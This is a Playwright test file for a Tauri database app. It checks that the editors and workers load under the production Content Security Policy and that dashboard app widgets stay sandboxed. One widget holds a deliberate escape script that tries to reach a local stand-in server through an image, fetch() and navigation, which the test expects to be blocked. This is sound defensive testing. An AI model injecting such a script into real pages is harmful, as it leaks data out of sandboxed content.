import { expect, test } from "bun:test";
import { resolve } from "node:path";
import { chromium, webkit } from "playwright";
import config from "../src-tauri/tauri.conf.json";
import { seedApp } from "./fixtures/perf-app";

function serveBuild() {
  const root = resolve("dist");
  const policy = Object.entries(config.app.security.csp)
    .map(([name, value]) => `${name} ${value}`)
    .join("; ");
  const server = Bun.serve({
    port: 0,
    async fetch(request) {
      const pathname = new URL(request.url).pathname;
      const path = resolve(root, `.${pathname}`);
      if (!path.startsWith(`${root}/`) && path !== root) return new Response(null, { status: 403 });
      const file = Bun.file(path);
      if (pathname !== "/" && (await file.exists())) return new Response(file);
      return new Response(Bun.file(resolve(root, "index.html")), {
        headers: { "Content-Type": "text/html", "Content-Security-Policy": policy },
      });
    },
  });
  return server;
}

test.skipIf(!process.env.L8DB_PRODUCTION_BROWSER)(
  "built app loads its editor and workers under production CSP",
  async () => {
    const server = serveBuild();
    const engine = process.env.L8DB_PRODUCTION_BROWSER === "webkit" ? webkit : chromium;
    const browser = await engine.launch();
    try {
      const page = await browser.newPage();
      const errors: string[] = [];
      page.on("pageerror", (error) => errors.push(error.message));
      const workers: string[] = [];
      page.on("worker", (worker) => workers.push(worker.url()));
      await seedApp(page, 20);
      await page.addInitScript(() => {
        const violations: string[] = [];
        Object.assign(window, { productionViolations: violations });
        document.addEventListener("securitypolicyviolation", (event) =>
          violations.push(`${event.violatedDirective}: ${event.blockedURI}`),
        );
      });
      await page.goto(`http://localhost:${server.port}/query`);
      await page.locator(".monaco-editor").first().waitFor({ timeout: 30000 });
      await page
        .getByRole("button", { name: "Statement ausführen", exact: true })
        .first()
        .waitFor();
      await page.waitForFunction(() => document.fonts.status === "loaded");
      if (workers.length === 0) await page.waitForEvent("worker", { timeout: 10000 });
      expect(workers.length).toBeGreaterThan(0);
      await page.locator(".monaco-editor .view-lines").first().click();
      await page.keyboard.insertText("select id from users");
      await page.keyboard.press("Alt+Shift+f");
      await page.waitForFunction(() =>
        document.querySelector(".monaco-editor .view-lines")?.textContent?.includes("SELECT"),
      );
      expect(workers.some((url) => url.includes("sql-format-worker"))).toBe(true);
      expect(
        await page.evaluate(
          () => (window as unknown as { productionViolations: string[] }).productionViolations,
        ),
      ).toEqual([]);
      await page.goto(`http://localhost:${server.port}/tables/public/table_0000`);
      await page.getByRole("button", { name: "Filter", exact: true }).click();
      await page.getByRole("tab", { name: "SQL", exact: true }).click();
      const compactEditor = page.locator(".cm-editor .cm-content");
      await compactEditor.click();
      await page.keyboard.insertText("select id from users");
      await page.keyboard.press("Alt+Shift+f");
      await page.waitForFunction(() =>
        document.querySelector(".cm-editor .cm-content")?.textContent?.startsWith("SELECT"),
      );
      expect(
        await page.evaluate(
          () => (window as unknown as { productionViolations: string[] }).productionViolations,
        ),
      ).toEqual([]);
      expect(errors).toEqual([]);
    } finally {
      await browser.close();
      server.stop(true);
    }
  },
  45000,
);

test.skipIf(!process.env.L8DB_PRODUCTION_BROWSER)(
  "dashboard apps run under production CSP and cannot leave their frame",
  async () => {
    const server = serveBuild();
    const leaks: string[] = [];
    const outside = Bun.serve({
      port: 0,
      fetch(request) {
        leaks.push(request.url);
        return new Response("ok");
      },
    });
    const app = (id: string, page: string, code: string) => ({
      id,
      chart: "table",
      datasetId: null,
      title: id,
      period: "all",
      page,
      block: { type: "app", code, data: {} },
      x: 0,
      y: 0,
      w: 12,
      h: 12,
    });
    const target = `http://localhost:${outside.port}/leak`;
    const dashboard = {
      id: "apps",
      connectionId: "perf",
      database: "l8db_perf",
      name: "Apps",
      datasets: [],
      widgets: [
        app(
          "React",
          "a",
          'import { motion } from "motion/react";\nimport { Star } from "lucide-react";\nexport default function App() { return <motion.h1 className="text-[33px]"><Star /> Hallo</motion.h1>; }',
        ),
        app(
          "Flucht",
          "b",
          `<p>x</p><script>const image = new Image(); image.src = "${target}?image"; fetch("${target}?fetch").catch(() => {}); setTimeout(() => { location.href = "${target}?navigate"; }, 300);</script>`,
        ),
      ],
      pages: [
        { id: "a", name: "Eins" },
        { id: "b", name: "Zwei" },
      ],
      refreshSec: 0,
      locked: true,
      createdAt: 1,
    };
    const engine = process.env.L8DB_PRODUCTION_BROWSER === "webkit" ? webkit : chromium;
    const browser = await engine.launch();
    try {
      const page = await browser.newPage();
      await seedApp(page, 20);
      await page.addInitScript((entry) => {
        if (window.top !== window) return;
        localStorage.setItem(
          "l8db-dashboards",
          JSON.stringify({ state: { dashboards: [entry], active: { perf: "apps" } }, version: 2 }),
        );
      }, dashboard);
      await page.goto(`http://localhost:${server.port}/dashboard`);
      const heading = page.frameLocator("iframe").getByRole("heading", { name: "Hallo" });
      await heading.waitFor({ timeout: 15000 });
      expect(await heading.locator("svg").count()).toBe(1);
      await page.waitForTimeout(200);
      expect(await heading.evaluate((node) => getComputedStyle(node).fontSize)).toBe("33px");
      await page.getByRole("button", { name: "Zwei", exact: true }).click();
      await page.getByText("eine andere Seite zu laden").waitFor({ timeout: 10000 });
      expect(await page.locator("iframe").count()).toBe(0);
      expect(leaks).toEqual([]);
    } finally {
      await browser.close();
      server.stop(true);
      outside.stop(true);
    }
  },
  45000,
);
